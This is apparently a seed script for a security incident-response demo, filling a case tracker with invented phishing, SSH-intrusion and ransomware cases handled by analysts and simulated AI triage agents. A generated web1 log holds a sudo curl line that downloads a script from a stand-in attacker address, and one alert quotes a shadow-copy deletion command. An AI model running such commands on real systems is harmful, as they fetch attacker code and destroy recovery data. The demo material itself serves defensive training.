// The example cases of the demo. Everything in here is invented: addresses and domains are from the ranges that are reserved for documentation.
import { Readable } from 'node:stream'
import type { build } from '../app.ts'
import { id, type Actor } from '../auth.ts'
import { clock, now, type Row } from '../db.ts'
import { LOOK } from '../look.ts'

const MIN = 60_000, H = 60, D = 1440
export const ME = 'you'
const key = (name: string): Actor => ({ type: 'key', id: name, name, role: 'analyst' }), FIRST: Actor = { type: 'agent', id: 'first', name: 'First look', role: 'analyst' }, MAIL: Actor = { type: 'agent', id: 'mail', name: 'Phishing check', role: 'analyst' }

export async function fill(x: ReturnType<typeof build>) {
  const { db, cases, config } = x
  const at = <T>(ago: number, f: () => T): T => { clock.shift = -ago * MIN; try { return f() } finally { clock.shift = 0 } }
  const person = (i: string, username: string, name: string, role: Actor['role']): Actor => { at(90 * D, () => db.run('INSERT INTO users(id, username, name, role, pass, created, seen) VALUES(?, ?, ?, ?, ?, ?, ?)', i, username, name, role, `${Buffer.alloc(16).toString('base64')}:${id(32)}`, now(), new Date().toISOString())); return { type: 'user', id: i, name, role } }
  const you = person(ME, 'you', 'You', 'admin'), marta = person('marta', 'marta', 'Marta Ruiz', 'analyst'), kenji = person('kenji', 'kenji', 'Kenji Mori', 'analyst'), olga = person('olga', 'olga', 'Olga Petrova', 'analyst')

  config.save('look', { ...LOOK, steps: [{ name: 'Containment', status: 'open' }, { name: 'Waiting for the user', status: 'waiting' }], fields: [{ name: 'Department', type: 'choice', options: ['IT', 'Shop', 'Finance', 'HR', 'Sales'], list: true }, { name: 'Root cause', type: 'choice', options: ['Phishing', 'Stolen password', 'Vulnerability', 'Wrong setup', 'Allowed test', 'Not known'], need: true }], times: { ...LOOK.times, on: true }, list: { ...LOOK.list, columns: ['score', 'status', 'time', 'assignee'] } })

  /* two months, so that the dashboard says something and has something to compare with */
  const past: [string, string, string, string, string][] = [['Reported email: “Invoice 20418”', 'Report button', 'medium', 'true_positive', 'Phishing'], ['Sign-in from a new country', 'Entra ID', 'medium', 'false_positive', 'Not known'], ['Port scan from the guest network', 'Firewall', 'low', 'harmless', 'Allowed test'], ['Suspicious PowerShell on IT-07', 'EDR', 'high', 'harmless', 'Allowed test'], ['Reported email: “Parcel on hold”', 'Report button', 'low', 'true_positive', 'Phishing'], ['Many failed sign-ins on vpn1', 'Wazuh', 'medium', 'false_positive', 'Wrong setup'], ['Macro in a document from outside', 'Mail gateway', 'medium', 'true_positive', 'Phishing']]
  const team = [marta, kenji, olga]
  const hours = [8, 9, 9, 10, 10, 11, 13, 14, 14, 15, 16, 9, 22, 3], today = Math.floor(Date.now() / 86400_000) * 86400_000
  const dates = Array.from({ length: 58 }, (_, i) => 60 - i).flatMap((d) => { const t = today - d * 86400_000, w = new Date(t).getUTCDay(); return Array.from({ length: w === 0 || w === 6 ? (d % 3 === 0 ? 1 : 0) : 1 + ((d * 7) % 3 === 0 ? 1 : 0) + (w === 1 ? 1 : 0) }, (_, k) => t + hours[(d * 5 + k * 3) % hours.length] * 3600_000 + ((d * 37 + k * 23) % 60) * MIN) })
  for (const [i, t] of dates.entries()) {
    const [title, from, severity, verdict, cause] = past[(i * 3 + Math.floor(i / past.length)) % past.length], ago = (Date.now() - t) / MIN, who = team[(i * 5) % 7 % 3], early = ago > 30 * D
    const c = at(ago, () => cases.alert(key(from), { title, severity, source: from, tags: from === 'Report button' || from === 'Mail gateway' ? ['phishing'] : from === 'Entra ID' ? ['account'] : from === 'Firewall' ? ['network'] : from === 'EDR' ? ['malware'] : ['linux'], observables: i % 9 === 4 ? ['203.0.113.40'] : i % 11 === 2 ? ['198.51.100.77'] : i % 13 === 5 ? [{ value: 'IT-07', type: 'host' }] : [] }).case)
    at(ago - (early ? 34 : 9) - ((i * 37) % 90), () => cases.update(who, c, { assignee: who.id }))
    at(ago - (early ? 300 : 150) - ((i * 211) % 1300), () => cases.update(who, c, { status: 'closed', verdict, fields: { root_cause: cause, department: ['IT', 'Shop', 'Finance', 'HR', 'Sales'][i % 5] } }))
  }

  const open = (ago: number, from: string, v: Row) => at(ago, () => cases.alert(key(from), { source: from, ...v }).case) as number
  const result = (by: Actor, c: number, value: string, tool: string, verdict: string, score: number | null, summary: string) => cases.recordAnalysis(by, c, { value, tool, verdict, score, summary })
  const last = (c: number) => db.get("SELECT max(id) i FROM activity WHERE case_id = ? AND kind IN ('comment', 'agent')", c)!.i
  const run = (by: Actor, c: number, why: string, answer: string, steps: Row[], asks: [string, Row, string?][] = []) => {
    const t = now(), r = db.run("INSERT INTO runs(case_id, agent, agent_name, status, why, steps, answer, tokens_in, tokens_out, started, finished) VALUES(?, ?, ?, 'done', ?, ?, ?, 0, 0, ?, ?)", c, by.id, by.name, why, JSON.stringify(steps.map((s) => ({ at: t, input: {}, ...s }))), answer, t, t).id
    for (const [op, input, decided] of asks) db.run('INSERT INTO proposals(run_id, case_id, op, input, status, decided_by, at) VALUES(?, ?, ?, ?, ?, ?, ?)', r, c, op, JSON.stringify({ case: c, ...input }), decided ? 'accepted' : 'open', decided ?? null, t)
    cases.log(by, c, 'agent', answer, { run: r }); cases.touch(c)
  }
  const file = async (by: Actor, ago: number, c: number, name: string, text: string) => { clock.shift = -ago * MIN; try { return (await cases.addFile(by, c, name, Readable.from([Buffer.from(text)]), 5e6)).id } finally { clock.shift = 0 } }

  /* an old case with an address that comes back */
  const old = open(9 * D, 'EDR', { title: 'Downloader on LT-114', severity: 'high', description: 'A script in the browser cache tried to load a second file from outside.', observables: ['203.0.113.7', { value: 'LT-114', type: 'host' }], tags: ['malware'] })
  at(9 * D - 20, () => cases.update(olga, old, { assignee: 'olga', fields: { department: 'Sales' } }))
  at(9 * D - 45, () => result(olga, old, '203.0.113.7', 'Reputation', 'malicious', 90, 'On 2 of 6 lists: attacks on SSH, malware downloads.'))
  at(9 * D - 60, () => cases.comment(olga, old, 'Blocked at the proxy before the second file arrived. LT-114 was installed again to be sure.', { note: true }))
  at(8 * D, () => cases.update(olga, old, { status: 'closed', verdict: 'true_positive', fields: { root_cause: 'Phishing' } }))

  const vpn = open(2 * D, 'Scanner', { title: 'Outdated VPN client on 12 laptops', severity: 'low', description: 'The scanner found version 4.2 of the VPN client on 12 laptops of the sales team. Version 4.6 closes a hole that lets a local user become administrator.', tags: ['patch'] })
  at(2 * D - 30, () => cases.addTasks(olga, vpn, ['Send version 4.6 to the 12 laptops', 'Scan again after a week']))

  const hr = open(26 * H, 'Proxy', { title: 'Large upload to a file sharing site from HR-03', severity: 'medium', description: 'HR-03 sent **3.8 GB** to a file sharing site within 20 minutes. The usual daily amount of this computer is below 100 MB.', observables: [{ value: 'HR-03', type: 'host' }, { value: 'p.lindt', type: 'user' }, 'files.example.net'], tags: ['data'] })
  at(25 * H, () => cases.update(olga, hr, { assignee: 'olga', fields: { department: 'HR' } }))
  at(25 * H - 8, () => result(olga, hr, 'files.example.net', 'Reputation', 'unknown', null, 'On no list. That does not prove that it is safe.'))
  at(25 * H - 15, () => cases.comment(olga, hr, 'The site is a normal file sharing service. I called Petra Lindt, no answer yet. Her calendar says “moving the applicant archive”.'))
  at(24 * H, () => cases.comment(marta, hr, 'Applicant data should not be there in any case. Can you ask who decided this?', { reply: last(hr) }))
  at(23 * H, () => { cases.comment(olga, hr, 'I wrote to the head of HR. We wait until tomorrow noon, then I lock the account.'); cases.update(olga, hr, { status: 'waiting_for_the_user' }) })
  at(22 * H, () => cases.comment(olga, hr, 'Locking the account is agreed with the head of IT, if nobody answers by noon.', { note: true }))

  const mail = open(20 * H, 'Report button', { title: 'Reported email: “Your mailbox is full”', severity: 'high', description: 'Reported by two people of the finance team. The link leads to a copy of the sign-in page.', observables: ['https://mailbox-quota.example/login', 'support@mailbox-quota.example', 'mailbox-quota.example'], tags: ['phishing'] })
  at(20 * H - 4, () => { result(MAIL, mail, 'https://mailbox-quota.example/login', 'URLScanner', 'malicious', 94, 'A copy of a Microsoft 365 sign-in page. The domain is two days old, and the form sends the password to another host.'); result(MAIL, mail, 'mailbox-quota.example', 'Reputation', 'suspicious', 50, 'On 1 of 6 lists: new domain used for phishing.') })
  at(20 * H - 5, () => run(MAIL, mail, 'case created, by Report button', '**This is phishing.** The page is a copy of the Microsoft 365 sign-in, on a domain that is two days old.\n\n- The form sends the password to another host.\n- Two people reported it. I do not know who else got it.\n\nNext: find everybody who received it, and who opened the link.', [{ tool: 'get_case' }, { tool: 'check_aprensec_url', input: { observable: 1 } }, { tool: 'check_aprensec_lookup', input: { observable: 3 } }, { tool: 'update_case', input: { severity: 'high' }, proposed: true }], [['update_case', { severity: 'high', reason: 'A working copy of the sign-in page, and more than one person got it.' }, 'Kenji Mori']]))
  at(19 * H, () => { cases.update(kenji, mail, { assignee: 'kenji', fields: { department: 'Finance' } }); cases.addTasks(kenji, mail, ['Get the original email with its headers', 'Find who else received it, and who clicked', 'Delete it from all mailboxes and block the sender', 'Reset passwords and sessions of people who typed them in']) })
  const tasks = db.all('SELECT id FROM tasks WHERE case_id = ? ORDER BY id', mail)
  await file(kenji, 19 * H - 12, mail, 'mailbox-full.eml', 'Received: from mx.mailbox-quota.example (198.51.100.61)\nFrom: Support <support@mailbox-quota.example>\nTo: finance@example.com\nSubject: Your mailbox is full\nDate: ' + new Date(Date.now() - 20.5 * H * MIN).toUTCString() + '\nAuthentication-Results: spf=fail dkim=none dmarc=fail\n\nYour mailbox has reached its limit. Confirm your account within 24 hours:\nhttps://mailbox-quota.example/login\n')
  at(19 * H - 14, () => { cases.updateTask(kenji, mail, tasks[0].id, { done: true }); cases.addObservables(kenji, mail, [{ value: '198.51.100.61', note: 'Sent the email' }]) })
  at(18 * H, () => cases.comment(kenji, mail, '31 people received it. Four opened the link, and one typed in the password: **j.weber** from accounting.'))
  at(18 * H - 3, () => cases.comment(marta, mail, 'Did you reset it already? @Kenji Mori'))
  at(18 * H - 9, () => cases.comment(kenji, mail, 'Yes, password and all sessions. No sign-in from outside before that, I checked the log.', { reply: last(mail) }))
  at(18 * H - 10, () => { cases.updateTask(kenji, mail, tasks[1].id, { done: true }); cases.updateTask(kenji, mail, tasks[3].id, { done: true }) })
  at(17 * H, () => cases.comment(kenji, mail, 'j.weber typed in the password at 14:12. Reset at 15:05. No sign-in from outside in between.', { note: true }))

  const scan = open(7 * H, 'Firewall', { title: 'Port scan from the guest network', severity: 'low', description: '192.0.2.44 tried 1,100 ports on three servers of the shop. Nothing was let through.', observables: ['192.0.2.44'], tags: ['network'] })
  at(6.5 * H, () => cases.update(you, scan, { assignee: ME, fields: { department: 'Shop' } }))

  /* the one to look at first */
  const web = open(5.2 * H, 'Wazuh', { title: 'Sign-in worked after 43 failures on web1', severity: 'high', key: 'ssh-web1', description: 'The account **backup** signed in to web1 with a password, from an address that had failed 43 times before. web1 is the public server of the shop.', observables: ['203.0.113.7', { value: 'web1', type: 'host', note: 'Public server of the shop' }, { value: 'backup', type: 'user' }], tags: ['linux', 'ssh'], raw: { rule: 40112, level: 12, agent: 'web1', srcip: '203.0.113.7', user: 'backup', failures: 43 } })
  at(5.2 * H - 1, () => result(FIRST, web, '203.0.113.7', 'Reputation', 'malicious', 90, 'On 2 of 6 lists: attacks on SSH, malware downloads.'))
  at(5.2 * H - 2, () => run(FIRST, web, 'case created, by Wazuh', `**Somebody got in.** 43 failed sign-ins and then one that worked, from an address that is on two lists.\n\n- The same address was in case #${old}, nine days ago.\n- The account **backup** should only be used at night, by the backup job.\n- I cannot see what was done after the sign-in. The log of web1 would show it.`, [{ tool: 'get_case' }, { tool: 'list_cases', input: { query: '203.0.113.7', status: 'all' } }, { tool: 'check_aprensec_lookup', input: { observable: 1 } }, { tool: 'set_score', input: { score: 88 }, proposed: true }, { tool: 'update_case', input: { severity: 'critical' }, proposed: true }], [['update_case', { severity: 'critical', reason: 'The sign-in worked, and web1 can be reached from the internet.' }, 'Marta Ruiz']]))
  at(5 * H, () => cases.update(marta, web, { assignee: 'marta', severity: 'critical', fields: { department: 'Shop' } }))
  at(5 * H - 3, () => cases.comment(marta, web, 'I take it. web1 goes off the network now, the shop runs on web2.'))
  at(5 * H - 11, () => { cases.update(marta, web, { status: 'containment' }); cases.addTasks(marta, web, ['Take web1 off the network', 'Collect logs and indicators from web1', 'Lock the account backup everywhere', 'Search 203.0.113.7 on the other servers']) })
  const wt = db.all('SELECT id FROM tasks WHERE case_id = ? ORDER BY id', web)
  at(5 * H - 14, () => cases.updateTask(marta, web, wt[0].id, { done: true }))
  const line = (s: number, t: string) => `${new Date(Date.now() - 5.3 * H * MIN + s * 1000).toISOString().slice(0, 19)}Z web1 ${t}`
  await file(kenji, 4.5 * H, web, 'web1-auth.log', [...Array.from({ length: 43 }, (_, i) => line(i * 4, `sshd[${2201 + i}]: Failed password for ${['root', 'admin', 'backup'][i % 3]} from 203.0.113.7 port ${41200 + i * 3} ssh2`)), line(180, 'sshd[2250]: Accepted password for backup from 203.0.113.7 port 41422 ssh2'), line(214, 'sudo: backup : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/curl -o /tmp/u.sh http://198.51.100.23/u.sh'), line(221, 'useradd[2291]: new user: name=svc-update, UID=1004, shell=/bin/bash'), line(230, "usermod[2296]: add 'svc-update' to group 'sudo'"), ''].join('\n'))
  at(4.4 * H, () => { cases.comment(kenji, web, 'The log is in. After the sign-in they loaded `u.sh` from 198.51.100.23 and made a new user **svc-update** with sudo. All within one minute, so this was a script.'); cases.addObservables(kenji, web, ['http://198.51.100.23/u.sh', { value: 'svc-update', type: 'user', note: 'Made by the attacker' }]) })
  at(4.3 * H, () => { const f = db.get('SELECT id FROM files WHERE case_id = ?', web)!.id; cases.recordAnalysis(kenji, web, { file_id: f, tool: 'Log analyzer', verdict: 'malicious', score: 92, summary: 'A password attack that worked. 43 failures, then a sign-in as backup, a download and a new administrator.' }); result(kenji, web, 'http://198.51.100.23/u.sh', 'URLScanner', 'suspicious', 61, 'A shell script that adds an SSH key and starts a program. The host has no name and no other page.') })
  at(4 * H, () => cases.comment(marta, web, 'Who else has the password of backup? It was the same on all servers until last year.', { reply: last(web) }))
  at(3.9 * H, () => cases.comment(kenji, web, 'web2 and db1 still had it. Changed on both, and I see no sign-in from outside there.'))
  at(3.8 * H, () => cases.updateTask(kenji, web, wt[2].id, { done: true }))
  at(3.5 * H, () => cases.comment(marta, web, 'Sign-in as **backup** from 203.0.113.7. The attacker had root for 34 minutes, until web1 was off the network. web1 will be installed again, not cleaned.', { note: true }))
  at(3.4 * H, () => cases.comment(marta, web, '@First look what is still open?', { ask: 'First look' }))
  at(3.35 * H, () => run(FIRST, web, 'Marta Ruiz asked in the conversation', 'Two things are still open:\n\n1. Nobody searched **203.0.113.7** and **198.51.100.23** on the other servers.\n2. The script added an SSH key. It may also be on web2, which is a copy of web1.\n\nThe score should follow the result of the log, which is clear.', [{ tool: 'get_case' }, { tool: 'read_file', input: { file: 1 } }, { tool: 'set_score', input: { score: 95 }, proposed: true }, { tool: 'add_tasks', input: {}, proposed: true }], [['set_score', { score: 95, reason: 'The sign-in, the download and the new administrator are all in the log.' }], ['add_tasks', { tasks: ['Search 198.51.100.23 in the proxy log', 'Compare authorized_keys on web2 with the last backup'] }]]))
  at(2 * H, () => cases.alert(key('Wazuh'), { title: 'Sign-in as backup on web2 was refused', severity: 'high', source: 'Wazuh', key: 'ssh-web1', observables: ['203.0.113.9'], description: 'Three tries from a neighbour of the known address.' }))

  const travel = open(3 * H, 'Entra ID', { title: 'Sign-in from two countries within one hour: m.keller', severity: 'medium', description: 'Madrid at 09:12 and Singapore at 09:58. Both with the right password, the second one without a second factor.', observables: [{ value: 'm.keller', type: 'user' }, '198.51.100.140'], tags: ['account'] })
  at(3 * H - 2, () => run(FIRST, travel, 'case created, by Entra ID', '**Not clear yet.** 198.51.100.140 belongs to a hosting company, and that can also be a VPN.\n\n- There was an old case like this, and it was a false alarm.\n- This time the second factor is missing, and then it was there.\n\nAsk m.keller if this was a VPN.', [{ tool: 'get_case' }, { tool: 'list_cases', input: { query: 'two countries', status: 'all' } }, { tool: 'set_score', input: { score: 45 }, proposed: true }], [['set_score', { score: 45, reason: 'The password was right, but there was no second factor.' }], ['add_tasks', { tasks: ['Call m.keller and ask about a VPN', 'Sign the account out everywhere if not'] }]]))

  open(52, 'Entra ID', { title: 'New administrator in the domain: svc-print', severity: 'high', description: 'The account **svc-print** was added to Domain Admins by o.admin. There is no change request for it.', observables: [{ value: 'svc-print', type: 'user' }, { value: 'o.admin', type: 'user' }], tags: ['account'] })

  const lock = open(11, 'EDR', { title: 'Files on FS-02 are being renamed to .lock3d', severity: 'critical', key: 'fs02-rename', description: 'A process on FS-02 renamed **2,310 files** within four minutes. FS-02 is the file server of the finance team.', observables: [{ value: 'FS-02', type: 'host' }, '3f786850e387550fdab836ed7e6dc881de23001b1a2b3c4d5e6f708192a3b4c5', { value: 'svc-scan', type: 'user' }], tags: ['ransomware'], raw: { host: 'FS-02', process: 'C:\\ProgramData\\scan\\svchost32.exe', user: 'svc-scan', renamed: 2310, seconds: 238 } })
  at(9, () => run(FIRST, lock, 'case created, by EDR', '**This looks like ransomware, and it is still running.** 2,310 files got a new ending in four minutes, by a program in a folder where none should be.\n\n- The account is **svc-scan**, a service account.\n- Nobody has this case yet.\n\nTake FS-02 off the network first. Do not switch it off, the key may still be in its memory.', [{ tool: 'get_case' }, { tool: 'set_score', input: { score: 97 }, proposed: true }, { tool: 'add_tasks', input: {}, proposed: true }], [['set_score', { score: 97, reason: 'Thousands of files renamed within minutes, by a program in ProgramData.' }], ['add_tasks', { tasks: ['Take FS-02 off the network, do not switch it off', 'Lock the account svc-scan', 'Check if the backup of last night can be read'] }]]))
  at(6, () => cases.alert(key('EDR'), { title: 'Shadow copies deleted on FS-02', severity: 'critical', source: 'EDR', key: 'fs02-rename', description: '`vssadmin delete shadows /all /quiet`' }))

  config.save('aprensec', { on: true, key: 'demo', url: 'https://www.aprensec.com/api/v1', checks: ['lookup', 'url', 'email', 'file', 'logs'], auto: [] })
  config.save('services', [{ id: 'demo', name: 'Example answers', type: 'openai', url: 'https://demo.invalid/v1', key: '' }])
  const agent = { on: true, service: 'demo', model: 'example', min_severity: 'low', mode: 'propose', events: [], tags: [], sources: [], max_steps: 8, max_tokens: 4000, daily_runs: 30, daily_tokens: 2_000_000 }
  config.save('agents', [{ ...agent, id: 'first', name: 'First look', about: 'Reads a case, checks what is in it and says how urgent it is.', events: ['case.created'], instructions: 'Look at a case as the first analyst would. Say what happened, how sure you are and why, and the next step.', tools: ['get_case', 'list_cases', 'aprensec.lookup', 'set_score', 'add_tasks'] },
    { ...agent, id: 'mail', name: 'Phishing check', about: 'Takes a suspicious email apart: sender, links, attachments.', instructions: 'Check the sender, the links and the attachments of the email. Say if it is phishing and why.', tools: ['get_case', 'read_file', 'aprensec.url', 'aprensec.lookup', 'set_score', 'add_tasks'] },
    { ...agent, id: 'report', name: 'Closing report', about: 'Writes a short summary for people who are not technical.', instructions: 'Write a summary of the case that a manager understands.', tools: ['get_case'] }])
}
